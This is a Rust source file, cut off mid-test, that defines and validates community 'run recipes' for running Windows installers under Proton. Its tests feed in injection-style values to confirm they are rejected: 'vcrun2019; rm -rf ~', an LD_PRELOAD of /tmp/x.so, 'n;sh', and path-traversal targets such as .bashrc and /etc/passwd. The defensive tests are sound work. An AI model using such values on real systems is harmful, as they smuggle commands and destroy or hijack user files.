//! Run recipes: how a Windows program is set up and run on Linux so that it works.
//!
//! Many Windows programs run through Proton as they are. Some need more: a newer
//! build of Proton, a library of Microsoft's put in first, a library of their own
//! switched off, a setting of the program's written before it first starts. People
//! work these out one program at a time, and a run recipe is that knowledge written
//! down once so that everybody's install does it: which Proton, which pieces
//! (`winetricks` names them), which overrides and settings, and where the program
//! ends up. Like the recipes for fetching an app from its maker's website
//! (`recipe`), they are shared in a repository of their own and checked there, and a
//! person's own in `~/.config/bilby/run-recipes/` come first.
//!
//! A run recipe says what, never how: it cannot name a command to run. What it may
//! set is listed here and checked, each kind against what it may hold, because a
//! recipe comes from someone else's hands: only the names of `winetricks` pieces,
//! only settings of Proton, Wine and the graphics layers by name, only files inside
//! the program's own Windows folder.
//!
//! It can also say which game it is in the database Lutris, Heroic and `umu-run`
//! share (Open Wine Components' umu-database): given that, Proton applies the
//! community's own fixes for the game by itself (umu-protonfixes).
//!
//! [The format was written from what Lutris's public install scripts and umu's
//! documentation show such programs to need. The recipes that come with it have
//! been checked for form, and what they lead to has been run with a stand-in for
//! `umu-run`; none has been run against a real Proton by anyone here.]

use crate::error::{Error, Result};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::Path;

/// The form run recipes are written in. A Crumpet Store that meets a newer one leaves it out.
pub const FORMAT: u32 = 1;

/// Where the shared list is published.
pub const SHARED: &str = "https://raw.githubusercontent.com/OnCrumpet/fetch-run-recipes/published/index.json";

fn first_format() -> u32 {
    1
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct RunRecipe {
    #[serde(default = "first_format")]
    pub format: u32,
    /// Lower-case letters, digits and hyphens: `ubisoft-connect`.
    pub id: String,
    /// The program, as people call it.
    pub name: String,
    /// The installers this is for, by file name, whatever the capitals. A `*` stands
    /// for any run of characters: `UbisoftConnectInstaller.exe`, `Battle.net-Setup*.exe`.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub installers: Vec<String>,
    /// And by where the installer is fetched from: the start of its address.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub addresses: Vec<String>,
    /// `standard` or `ge`. Left out, the person's own choice stands.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub proton: Option<String>,
    /// Which game this is in the database `umu-run` shares with Lutris and Heroic.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub umu: Option<Umu>,
    /// Pieces put into its Windows first, by the names `winetricks` knows them by.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub winetricks: Vec<String>,
    /// Libraries to take from Windows' side or Wine's, or to switch off:
    /// `"nvapi,nvapi64": "disabled"`.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub overrides: BTreeMap<String, String>,
    /// Settings of Proton, Wine and the graphics layers, by name.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub environment: BTreeMap<String, String>,
    /// What the installer is told, in place of what its kind is usually told.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub installer_arguments: Option<Vec<String>>,
    /// Where the program is once installed, inside its Windows: `drive_c/Program Files/…`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub program: Option<String>,
    /// What the program is told each time it starts.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub arguments: Vec<String>,
    /// Small files of settings written into its Windows before it is installed.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub files: Vec<Written>,
    /// Anything the person should know, in a sentence or two.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub notes: String,
    /// Who ran it for real, with what and when. Left out for one nobody has.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tried: Option<Tried>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Umu {
    /// `umu-1174180`, `umu-starcitizen`.
    pub id: String,
    /// The store the game was bought at, as the database names it: `gog`, `egs`,
    /// `ubisoft`, `none`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub store: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Written {
    /// Inside the program's Windows. `{user}` stands for the Windows user's name.
    pub path: String,
    pub content: String,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
#[serde(deny_unknown_fields)]
pub struct Tried {
    /// `2026-11-30`.
    pub date: String,
    /// The Proton it was run on: `GE-Proton10-25`.
    pub proton: String,
    /// The system: `Arch Linux`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub system: String,
}

/// The settings a recipe may give a value: those of Proton, Wine and the graphics
/// layers, by how their names begin. Anything else would be a way to change how
/// the system itself runs things.
const SETTINGS: [&str; 9] = ["PROTON_", "DXVK_", "VKD3D_", "WINE_", "STAGING_", "SDL_", "MESA_", "RADV_", "__GL_"]; // (not shown)

/// And the ones that are the store's own to set, whatever their names begin with.
const KEPT: [&str; 6] = ["WINEPREFIX", "WINEDLLOVERRIDES", "WINESERVER", "WINELOADER", "WINEDLLPATH", "PROTONPATH"]; // (not shown)

fn valid_id(id: &str) -> bool {
    (1..=60).contains(&id.len())
        && id.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
        && !id.starts_with('-')
        && !id.ends_with('-')
}

/// A path inside a program's Windows, and nowhere else.
fn inside(path: &str) -> bool {
    path.starts_with("drive_c/")
        && path.len() <= 300
        && !path.contains('\\')
        && !path.chars().any(|c| c.is_control())
        && path.split('/').all(|part| !part.is_empty() && part != "." && part != "..")
}

fn plain(text: &str, most: usize) -> bool {
    text.chars().count() <= most && !text.chars().any(|c| c.is_control())
}

impl RunRecipe {
    /// What is wrong with the recipe as written. `None` when it can be used.
    pub fn problem(&self) -> Option<String> {
        if self.format == 0 || self.format > FORMAT {
            return Some(format!(
                "it is written in form {}, and this Crumpet Store reads up to form {FORMAT}",
                self.format
            ));
        }
        if !valid_id(&self.id) {
            return Some("its id must be lower-case letters, digits and hyphens, sixty at most".into());
        }
        if self.name.trim().is_empty() || self.name.len() > 80 {
            return Some("it needs a name of at most eighty characters".into());
        }
        if self.installers.is_empty() && self.addresses.is_empty() {
            return Some("it must say which installer it is for: \"installers\" or \"addresses\"".into());
        }
        if self.installers.len() > 12 || self.addresses.len() > 12 {
            return Some("it names more than twelve installers or addresses".into());
        }
        for name in &self.installers {
            let fine = (5..=100).contains(&name.len())
                && name.chars().all(|c| c.is_ascii_alphanumeric() || "._-+* ()".contains(c))
                && name.chars().filter(|c| c.is_ascii_alphanumeric()).count() >= 4;
            if !fine {
                return Some(format!("\"{name}\" is not an installer's file name (a * may stand for part of one)"));
            }
        }
        for address in &self.addresses {
            let host = address.strip_prefix("https://").and_then(|rest| rest.split('/').next()).unwrap_or("");
            if !host.contains('.') || address.len() > 200 || !plain(address, 200) || !address[8..].contains('/') {
                return Some(format!("\"{address}\" is not the start of an https address, host and all"));
            }
        }
        if let Some(proton) = &self.proton {
            if !matches!(proton.as_str(), "standard" | "ge") {
                return Some("\"proton\" is \"standard\" or \"ge\"".into());
            }
        }
        if let Some(umu) = &self.umu {
            let rest = umu.id.strip_prefix("umu-").unwrap_or("");
            let id = (1..=40).contains(&rest.len())
                && rest.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_' || b == b'-');
            let store = umu.store.len() <= 20 && umu.store.bytes().all(|b| b.is_ascii_lowercase());
            if !id || !store {
                return Some("\"umu\" needs an id such as umu-1174180 and a store in small letters".into());
            }
        }
        if self.winetricks.len() > 24 {
            return Some("it names more than twenty-four winetricks pieces".into());
        }
        for piece in &self.winetricks {
            let fine = (2..=40).contains(&piece.len())
                && piece.bytes().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_');
            if !fine {
                return Some(format!("\"{piece}\" is not the name of a winetricks piece"));
            }
        }
        for (libraries, how) in &self.overrides {
            let named = (1..=120).contains(&libraries.len())
                && libraries.bytes().all(|b| b.is_ascii_alphanumeric() || b"_.,-".contains(&b));
            let known = matches!(how.as_str(), "native" | "builtin" | "native,builtin" | "builtin,native" | "disabled");
            if !named || !known {
                return Some(format!(
                    "the override of \"{libraries}\" must name libraries and say native, builtin, both in an order, or disabled"
                ));
            }
        }
        if self.environment.len() > 24 {
            return Some("it sets more than twenty-four settings".into());
        }
        for (name, value) in &self.environment {
            let shaped = name.bytes().all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_');
            let allowed = SETTINGS.iter().any(|start| name.starts_with(start)) && !KEPT.contains(&name.as_str());
            if !shaped || !allowed || name.len() > 60 {
                return Some(format!(
                    "\"{name}\" is not a setting of Proton, Wine or the graphics layers that a recipe may set"
                ));
            }
            if !plain(value, 200) {
                return Some(format!("the value of \"{name}\" is too long or holds something that is not text"));
            }
        }
        let told: Vec<&String> = self.installer_arguments.iter().flatten().chain(&self.arguments).collect();
        if told.len() > 16 || told.iter().any(|word| word.is_empty() || !plain(word, 200)) {
            return Some("what the installer or the program is told must be a few plain words".into());
        }
        if self.program.as_deref().is_some_and(|path| !inside(path) || !path.to_lowercase().ends_with(".exe")) {
            return Some("\"program\" must be an .exe inside its Windows: drive_c/…".into());
        }
        if self.files.len() > 8 {
            return Some("it writes more than eight files".into());
        }
        for file in &self.files {
            if !inside(&file.path.replace("{user}", "user")) {
                return Some(format!("\"{}\" is not a file inside its Windows: drive_c/…", file.path));
            }
            if file.content.len() > 16 * 1024 || file.content.contains('\0') {
                return Some(format!("what is written to \"{}\" must be text of at most 16 KB", file.path));
            }
        }
        if !plain(&self.notes.replace('\n', " "), 600) {
            return Some("its notes are too long".into());
        }
        None
    }

    /// Is this recipe for an installer of this file name, fetched from this address?
    pub fn is_for(&self, file_name: &str, address: &str) -> bool {
        let name = file_name.to_lowercase();
        self.installers.iter().any(|pattern| matches(&pattern.to_lowercase(), &name))
            || self.addresses.iter().any(|start| address.starts_with(start.as_str()))
    }

    /// The libraries it overrides, as Wine reads them in one setting:
    /// `nvapi,nvapi64=d;d3d11=n,b`.
    pub fn overrides_setting(&self) -> String {
        self.overrides
            .iter()
            .map(|(libraries, how)| {
                let short = match how.as_str() {
                    "native" => "n",
                    "builtin" => "b",
                    "native,builtin" => "n,b",
                    "builtin,native" => "b,n",
                    _ => "d",
                };
                format!("{libraries}={short}")
            })
            .collect::<Vec<_>>()
            .join(";")
    }
}

/// Does a file name fit a pattern in which `*` stands for any run of characters?
fn matches(pattern: &str, name: &str) -> bool {
    let mut parts = pattern.split('*');
    let first = parts.next().unwrap_or("");
    let Some(mut rest) = name.strip_prefix(first) else { return false };
    let mut parts: Vec<&str> = parts.collect();
    let Some(last) = parts.pop() else { return rest.is_empty() };
    for part in parts {
        match rest.find(part) {
            Some(at) => rest = &rest[at + part.len()..],
            None => return false,
        }
    }
    rest.ends_with(last)
}

/// How many people said a recipe worked for them, and how many that it did not, on
/// one kind of system (`arch`, `debian`, `fedora`, …: see [`system_here`]).
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
pub struct Tally {
    pub system: String,
    #[serde(default)]
    pub works: u32,
    #[serde(default)]
    pub fails: u32,
}

/// What people have said of a recipe. They say it from Crumpet Store, each under their own
/// GitHub name, as a comment on the recipe's own issue in the recipes' repository
/// (see `report::Vote`); one person's latest word is the one that counts. The
/// repository counts them when it publishes the list.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize, Serialize)]
pub struct Record {
    /// The issue their words are kept on. 0 where there is none yet.
    #[serde(default)]
    pub issue: u64,
    /// When somebody last said it worked: `2026-11-30`.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub last: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub votes: Vec<Tally>,
}

/// How many must have said a recipe works on a kind of system before it is used
/// there without being chosen, and how many times those who said it does not.
pub const ENOUGH: u32 = 3;

impl Record {
    /// (works, fails) on one kind of system.
    pub fn on(&self, system: &str) -> (u32, u32) {
        self.votes
            .iter()
            .filter(|tally| tally.system == system)
            .fold((0, 0), |sum, tally| (sum.0 + tally.works, sum.1 + tally.fails))
    }

    /// (works, fails) on every kind of system together.
    pub fn everywhere(&self) -> (u32, u32) {
        self.votes.iter().fold((0, 0), |sum, tally| (sum.0 + tally.works, sum.1 + tally.fails))
    }

    /// Have enough people on this kind of system said it works for it to be used
    /// there by default? Words from other systems do not count towards it: what
    /// works on one often does not on another.
    pub fn enough(&self, system: &str) -> bool {
        let (works, fails) = self.on(system);
        works >= ENOUGH && works >= fails.saturating_mul(ENOUGH)
    }
}

/// A list of run recipes as it is published or bundled.
#[derive(Debug, Clone, Default, Deserialize, Serialize)]
pub struct Shelf {
    #[serde(default = "first_format")]
    pub format: u32,
    #[serde(default)]
    pub recipes: Vec<serde_json::Value>,
    /// What people have said of each, by its id.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub records: BTreeMap<String, Record>,
}

/// What people have said of the recipes in a list. Nothing for a list without any.
pub fn records(text: &str) -> BTreeMap<String, Record> {
    serde_json::from_str::<Shelf>(text).map(|shelf| shelf.records).unwrap_or_default()
}

/// The usable recipes in a list. One that is broken, or in a newer form than this
/// Crumpet Store reads, is left out and the rest still count. `None` when the text is no
/// such list at all.
pub fn shelf(text: &str) -> Option<Vec<RunRecipe>> {
    let shelf: Shelf = serde_json::from_str(text).ok()?;
    let mut seen = std::collections::HashSet::new();
    Some(
        shelf
            .recipes
            .into_iter()
            .filter_map(|one| serde_json::from_value::<RunRecipe>(one).ok())
            .filter(|recipe| recipe.problem().is_none() && seen.insert(recipe.id.clone()))
            .collect(),
    )
}

/// The run recipes that came with this version of Crumpet Store.
pub fn bundled() -> Vec<RunRecipe> {
    shelf(include_str!("../data/run-recipes.json")).unwrap_or_default()
}

/// The published list, with every bundled recipe it does not have added after it, so
/// that a recipe shipped in this Crumpet Store is not hidden by a list published before it.
/// A published recipe wins over a bundled one of the same id.
pub fn with_bundled(published: Vec<RunRecipe>) -> Vec<RunRecipe> {
    let mut all = published;
    let missing: Vec<RunRecipe> = bundled().into_iter().filter(|one| !all.iter().any(|had| had.id == one.id)).collect();
    all.extend(missing);
    all
}

/// Read one recipe from a file's text, with what is wrong with it when something is.
pub fn read(text: &str, file_name: &str) -> std::result::Result<RunRecipe, String> {
    let recipe: RunRecipe = serde_json::from_str(text).map_err(|e| format!("it is not a run recipe: {e}"))?;
    if let Some(problem) = recipe.problem() {
        return Err(problem);
    }
    if file_name.strip_suffix(".json") != Some(recipe.id.as_str()) {
        return Err(format!("its file must be named after its id: {}.json", recipe.id));
    }
    Ok(recipe)
}

/// Read every recipe in a folder (each a `.json` file named after its id): the good
/// ones, and for each bad one its file and what is wrong.
pub fn read_folder(folder: &Path) -> (Vec<RunRecipe>, Vec<(std::path::PathBuf, String)>) {
    let mut paths: Vec<std::path::PathBuf> =
        std::fs::read_dir(folder).into_iter().flatten().flatten().map(|entry| entry.path()).collect();
    paths.retain(|path| path.extension().is_some_and(|ext| ext == "json") && path.is_file());
    paths.sort();
    let (mut good, mut bad): (Vec<RunRecipe>, Vec<_>) = (Vec::new(), Vec::new());
    for path in paths {
        let name = path.file_name().unwrap_or_default().to_string_lossy().to_string();
        let said = std::fs::read_to_string(&path).map_err(|e| e.to_string()).and_then(|text| read(&text, &name));
        match said {
            Ok(recipe) if good.iter().any(|seen: &RunRecipe| seen.id == recipe.id) => {
                bad.push((path, "another file has the same id".to_string()));
            }
            Ok(recipe) => good.push(recipe),
            Err(why) => bad.push((path, why)),
        }
    }
    (good, bad)
}

/// One recipe as the text of its file.
pub fn as_text(recipe: &RunRecipe) -> String {
    serde_json::to_string_pretty(recipe).unwrap_or_default() + "\n"
}

/// Recipes as the one list that is published.
pub fn as_shelf(recipes: &[RunRecipe]) -> String {
    let shelf = Shelf {
        format: first_format(),
        recipes: recipes.iter().filter_map(|recipe| serde_json::to_value(recipe).ok()).collect(),
        records: BTreeMap::new(),
    };
    serde_json::to_string_pretty(&shelf).unwrap_or_default() + "\n"
}

/// A recipe that fits an installer, as it is offered to the person.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Offer {
    pub recipe: RunRecipe,
    /// From the person's own folder.
    pub own: bool,
    /// What people have said of it. None for the person's own, and for one nobody
    /// has said anything of.
    pub record: Option<Record>,
}

/// Every recipe that fits an installer: the person's own first (in `own`, a
/// folder), then those of the shared list as published, or of what came with Crumpet Store
/// where that cannot be fetched. One of the person's own stands in for a shared one
/// of the same id.
pub fn offers(http: &dyn crate::http::Http, own: &Path, file_name: &str, address: &str) -> Vec<Offer> {
    let (mine, _) = read_folder(own);
    let mut found: Vec<Offer> = mine
        .into_iter()
        .filter(|recipe| recipe.is_for(file_name, address))
        .map(|recipe| Offer { recipe, own: true, record: None })
        .collect();
    let published =
        crate::moved::get(http, SHARED).ok().filter(|text| shelf(text).is_some_and(|list| !list.is_empty()));
    let (shared, mut said) = match &published {
        Some(text) => (with_bundled(shelf(text).unwrap_or_default()), records(text)),
        None => (bundled(), BTreeMap::new()),
    };
    for recipe in shared.into_iter().filter(|recipe| recipe.is_for(file_name, address)) {
        if !found.iter().any(|offer| offer.recipe.id == recipe.id) {
            let record = said.remove(&recipe.id);
            found.push(Offer { recipe, own: false, record });
        }
    }
    found
}

/// The kind of system this is, as people's words about recipes are counted by.
pub fn system_here() -> String {
    let text = std::fs::read_to_string("/etc/os-release")
        .or_else(|_| std::fs::read_to_string("/usr/lib/os-release"))
        .unwrap_or_default();
    system_of(crate::platform::parse_os_release(&text).1).to_string()
}

pub fn system_of(family: crate::platform::LinuxFamily) -> &'static str {
    use crate::platform::LinuxFamily;
    match family {
        LinuxFamily::Arch => "arch",     // (not shown)
        LinuxFamily::Debian => "debian", // (not shown)
        LinuxFamily::Fedora => "fedora", // (not shown)
        LinuxFamily::Suse => "suse",     // (not shown)
        LinuxFamily::Alpine => "alpine", // (not shown)
        LinuxFamily::Other => "other",   // (not shown)
    }
}

/// Which of the recipes offered is used. What the person chose, where they chose
/// (`Some("")` is their choosing none); else their own; else the one most people
/// on this kind of system say works, where enough have said so (see
/// [`Record::enough`]). One that has not that weight is never used unasked: it is
/// there for the person to choose.
pub fn pick<'a>(offers: &'a [Offer], chosen: Option<&str>, system: &str) -> Option<&'a Offer> {
    match chosen {
        Some("") => return None,
        Some(id) => {
            if let Some(offer) = offers.iter().find(|offer| offer.recipe.id == id) {
                return Some(offer);
            }
            // What they chose is no longer offered: as if they had not chosen.
        }
        None => {}
    }
    if let Some(own) = offers.iter().find(|offer| offer.own) {
        return Some(own);
    }
    let lead =
        |offer: &Offer| offer.record.as_ref().map(|record| record.on(system)).map(|(w, f)| i64::from(w) - i64::from(f));
    offers
        .iter()
        .filter(|offer| offer.record.as_ref().is_some_and(|record| record.enough(system)))
        // The first of equals: `max_by_key` would take the last.
        .fold(None, |best: Option<&Offer>, offer| match best {
            Some(best) if lead(best) >= lead(offer) => Some(best),
            _ => Some(offer),
        })
}

/// Where the person's choices of recipe are kept: for each program (by the name of
/// its folder, see `winrun::folder_for`) the id of a recipe, or nothing for none.
fn choices_file(config: &Path) -> std::path::PathBuf {
    config.join("run-recipe-choices.json")
}

/// What the person chose for a program: `None` when they have not, `Some("")` for
/// no recipe, else a recipe's id.
pub fn chosen(config: &Path, program: &str) -> Option<String> {
    let text = std::fs::read_to_string(choices_file(config)).ok()?;
    serde_json::from_str::<BTreeMap<String, String>>(&text).ok()?.remove(program)
}

/// Keep the person's choice for a program (`None` to go back to having none).
pub fn choose(config: &Path, program: &str, choice: Option<&str>) -> Result<()> {
    let file = choices_file(config);
    let mut all: BTreeMap<String, String> =
        std::fs::read_to_string(&file).ok().and_then(|text| serde_json::from_str(&text).ok()).unwrap_or_default();
    match choice {
        Some(id) => drop(all.insert(program.to_string(), id.to_string())),
        None => drop(all.remove(program)),
    }
    std::fs::create_dir_all(config)?;
    std::fs::write(file, serde_json::to_string_pretty(&all)?)?;
    Ok(())
}

/// Start a run recipe from one of Lutris's install scripts, as its site gives them
/// (`https://lutris.net/api/installers/<name>`): the parts a run recipe can say are
/// taken over, and everything else is listed for whoever is writing the recipe to
/// look at. A Lutris script can run any command; a run recipe cannot, so what comes
/// out is a draft for a person to read, try and propose, never something followed
/// as it is. [Read against Lutris's scripts for Ubisoft Connect and Battle.net.]
pub fn from_lutris(answer: &str, which: usize) -> std::result::Result<(RunRecipe, Vec<String>), String> {
    let value: serde_json::Value =
        serde_json::from_str(answer).map_err(|e| format!("Lutris's answer is not JSON: {e}"))?;
    let results = value.get("results").and_then(|r| r.as_array()).ok_or("Lutris's answer lists no install scripts")?;
    let one = results.get(which).ok_or_else(|| format!("Lutris has {} scripts under that name", results.len()))?;
    let script = one.get("script").ok_or("that entry has no script")?;
    let text = |value: Option<&serde_json::Value>| value.and_then(|v| v.as_str()).unwrap_or("").to_string();
    let mut left_out: Vec<String> = Vec::new();
    let slug = text(one.get("game_slug"));
    let mut recipe = RunRecipe {
        format: FORMAT,
        id: slug.chars().filter(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || *c == '-').collect(),
        name: text(one.get("name")),
        ..RunRecipe::default()
    };
    // The installer it fetches: by its file's name, and by the folder it lies in.
    let mut installer_key = String::new();
    for file in script.get("files").and_then(|f| f.as_array()).into_iter().flatten() {
        for (key, address) in file.as_object().into_iter().flatten() {
            let address = match address {
                serde_json::Value::String(text) => text.clone(),
                other => text(other.get("url")),
            };
            let path = address.split(['?', '#']).next().unwrap_or("");
            let name = path.rsplit('/').next().unwrap_or("").to_string();
            // The installer is the file the script runs: by its name where its address
            // ends in one, else by where it is fetched from ("…/getInstaller?os=win").
            let run = script.get("installer").and_then(|i| i.as_array()).is_some_and(|steps| {
                steps.iter().any(|step| text(step.get("task").and_then(|t| t.get("executable"))) == *key)
            });
            let exe = name.to_lowercase().ends_with(".exe");
            if address.starts_with("https://") && (exe || run) && installer_key.is_empty() {
                installer_key = key.clone();
                match exe {
                    true => {
                        recipe.addresses.push(address[..path.len() - name.len()].to_string());
                        recipe.installers.push(name);
                    }
                    false => recipe.addresses.push(path[..path.len() - name.len()].to_string()),
                }
            } else {
                left_out.push(format!("a file it fetches: {key} from {address}"));
            }
        }
    }
    // Inside its Windows, as a run recipe writes paths.
    let within = |path: &str| -> String {
        path.replace("$GAMEDIR/", "").replace("$USER", "{user}").trim_start_matches('/').to_string()
    };
    for step in script.get("installer").and_then(|i| i.as_array()).into_iter().flatten() {
        if let Some(file) = step.get("write_file") {
            recipe.files.push(Written { path: within(&text(file.get("file"))), content: text(file.get("content")) });
            continue;
        }
        // A settings file written as JSON: the same, written out.
        if let Some(file) = step.get("write_json") {
            let content = file.get("data").and_then(|data| serde_json::to_string_pretty(data).ok()).unwrap_or_default();
            recipe.files.push(Written { path: within(&text(file.get("file"))), content: content + "\n" });
            continue;
        }
        let task = step.get("task");
        match text(task.and_then(|t| t.get("name"))).as_str() {
            "create_prefix" => {}
            "winetricks" => {
                recipe.winetricks.extend(text(task.and_then(|t| t.get("app"))).split_whitespace().map(str::to_string));
            }
            "wineexec"
                if text(task.and_then(|t| t.get("executable"))) == installer_key && !installer_key.is_empty() =>
            {
                let said = text(task.and_then(|t| t.get("args")));
                if !said.is_empty() {
                    recipe.installer_arguments = Some(said.split_whitespace().map(str::to_string).collect());
                }
            }
            _ => left_out.push(format!("a step a run recipe cannot say: {step}")),
        }
    }
    recipe.winetricks.dedup();
    let program = within(&text(script.get("game").and_then(|g| g.get("exe"))));
    if !program.is_empty() {
        recipe.program = Some(program);
    }
    for (libraries, how) in
        script.get("wine").and_then(|w| w.get("overrides")).and_then(|o| o.as_object()).into_iter().flatten()
    {
        let how = match how.as_str().unwrap_or("") {
            "n" => "native".to_string(),
            "b" => "builtin".to_string(),
            "n,b" => "native,builtin".to_string(),
            "b,n" => "builtin,native".to_string(),
            "d" | "" => "disabled".to_string(),
            other => other.to_string(),
        };
        recipe.overrides.insert(libraries.clone(), how);
    }
    for (name, value) in
        script.get("system").and_then(|s| s.get("env")).and_then(|e| e.as_object()).into_iter().flatten()
    {
        let allowed = SETTINGS.iter().any(|start| name.starts_with(start)) && !KEPT.contains(&name.as_str());
        match (allowed, value.as_str()) {
            (true, Some(value)) => drop(recipe.environment.insert(name.clone(), value.to_string())),
            _ => left_out.push(format!("a setting a run recipe may not set: {name}")),
        }
    }
    for other in ["wine", "system"] {
        for (key, value) in script.get(other).and_then(|w| w.as_object()).into_iter().flatten() {
            if !matches!(key.as_str(), "overrides" | "env") {
                left_out.push(format!("{other}.{key}: {value}"));
            }
        }
    }
    recipe.notes = "Started from Lutris's install script. Not yet run by whoever wrote this recipe.".to_string();
    Ok((recipe, left_out))
}

/// Write a recipe's files into a program's Windows. Nothing outside it is touched:
/// each path was checked to lie inside, and is checked again against the folder.
pub fn write_files(recipe: &RunRecipe, prefix: &Path) -> Result<()> {
    for file in &recipe.files {
        // Proton's Windows user is always called this.
        let path = file.path.replace("{user}", "steamuser");
        if !inside(&path) {
            return Err(Error::Unsupported(format!(
                "The run recipe names a file outside the program's folder: {path}"
            )));
        }
        let target = prefix.join(&path);
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::write(&target, &file.content)?;
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    pub(crate) const UBISOFT: &str = r#"{
      "format": 1, "id": "ubisoft-connect", "name": "Ubisoft Connect",
      "installers": ["UbisoftConnectInstaller.exe"],
      "addresses": ["https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/"],
      "proton": "ge",
      "winetricks": ["d3dcompiler_43", "corefonts"],
      "overrides": { "nvapi,nvapi64": "disabled" },
      "environment": { "PROTON_ENABLE_NVAPI": "0" },
      "installer_arguments": ["/S"],
      "program": "drive_c/Program Files (x86)/Ubisoft/Ubisoft Game Launcher/UbisoftConnect.exe",
      "files": [ { "path": "drive_c/users/{user}/AppData/Local/Ubisoft Game Launcher/settings.yaml",
                   "content": "overlay:\n  enabled: false\n" } ],
      "notes": "Its overlay is switched off: it does not draw under Proton."
    }"#;

    fn ubisoft() -> RunRecipe {
        serde_json::from_str(UBISOFT).unwrap()
    }

    #[test]
    fn a_run_recipe_is_read_and_found_for_its_installer() {
        let recipe = ubisoft();
        assert_eq!(recipe.problem(), None);
        assert!(recipe.is_for("ubisoftconnectinstaller.EXE", "https://example.com/x"));
        assert!(recipe.is_for("setup.exe", "https://ubistatic3-a.akamaihd.net/orbit/launcher_installer/setup.exe"));
        assert!(!recipe.is_for("setup.exe", "https://example.com/setup.exe"));
        assert_eq!(recipe.overrides_setting(), "nvapi,nvapi64=d");
        // A star stands for part of a name.
        let mut battle = recipe.clone();
        battle.installers = vec!["Battle.net-Setup*.exe".into()];
        battle.addresses.clear();
        assert!(battle.is_for("battle.net-setup-enUS.exe", "") && battle.is_for("Battle.net-Setup.exe", ""));
        assert!(!battle.is_for("battle.net-setup.exe.torrent", "") && !battle.is_for("other-setup.exe", ""));
        // Written out, it reads back the same.
        assert_eq!(shelf(&as_shelf(std::slice::from_ref(&recipe))).unwrap(), [recipe]);
        // Every recipe that comes with Crumpet Store is usable.
        let raw: Shelf = serde_json::from_str(include_str!("../data/run-recipes.json")).unwrap();
        assert_eq!(bundled().len(), raw.recipes.len());
    }

    #[test]
    fn a_run_recipe_can_say_what_but_never_how() {
        let wrong = |change: &dyn Fn(&mut RunRecipe)| {
            let mut recipe = ubisoft();
            change(&mut recipe);
            recipe.problem().unwrap_or_default()
        };
        // No setting of the system's own, and none of the store's.
        assert!(wrong(&|r| drop(r.environment.insert("LD_PRELOAD".into(), "/tmp/x.so".into()))).contains("may set"));
        assert!(wrong(&|r| drop(r.environment.insert("PATH".into(), "/tmp".into()))).contains("may set"));
        assert!(wrong(&|r| drop(r.environment.insert("WINEPREFIX".into(), "/".into()))).contains("may set"));
        assert!(wrong(&|r| drop(r.environment.insert("PROTON_LOG".into(), "1\nrm -rf".into()))).contains("not text"));
        // No piece that is more than a name, no override that is more than a word.
        assert!(wrong(&|r| r.winetricks.push("vcrun2019; rm -rf ~".into())).contains("winetricks piece"));
        assert!(wrong(&|r| drop(r.overrides.insert("d3d11".into(), "n;sh".into()))).contains("override"));
        // No file and no program outside its own Windows.
        assert!(wrong(&|r| r.files[0].path = "drive_c/../../.bashrc".into()).contains("inside its Windows"));
        assert!(wrong(&|r| r.files[0].path = "/etc/passwd".into()).contains("inside its Windows"));
        assert!(wrong(&|r| r.program = Some("drive_c/../run.exe".into())).contains("\"program\""));
        assert!(wrong(&|r| r.program = Some("drive_c/x.sh".into())).contains("\"program\""));
        // It must say what it is for, and in a form this Crumpet Store reads.
        assert!(wrong(&|r| {
            r.installers.clear();
            r.addresses.clear();
        })
        .contains("which installer"));
        assert!(wrong(&|r| r.installers = vec!["*".into()]).contains("file name"));
        assert!(wrong(&|r| r.addresses = vec!["https://".into()]).contains("address"));
        assert!(wrong(&|r| r.format = 9).contains("form 9"));
        assert!(wrong(&|r| r.proton = Some("mine".into())).contains("\"proton\""));
        assert!(wrong(&|r| r.umu = Some(Umu { id: "umu-1 && x".into(), store: "gog".into() })).contains("\"umu\""));
        // A word it does not know is not a recipe at all: nothing is quietly skipped.
        assert!(serde_json::from_str::<RunRecipe>(&UBISOFT.replacen("\"notes\"", "\"run\": \"sh x\", \"notes\"", 1))
            .is_err());
    }

    #[test]
    fn a_recipe_is_used_unasked_only_with_enough_weight_on_this_kind_of_system() {
        let offer = |id: &str, own: bool, votes: &[(&str, u32, u32)]| Offer {
            recipe: RunRecipe { id: id.into(), ..ubisoft() },
            own,
            record: (!votes.is_empty()).then(|| Record {
                issue: 4,
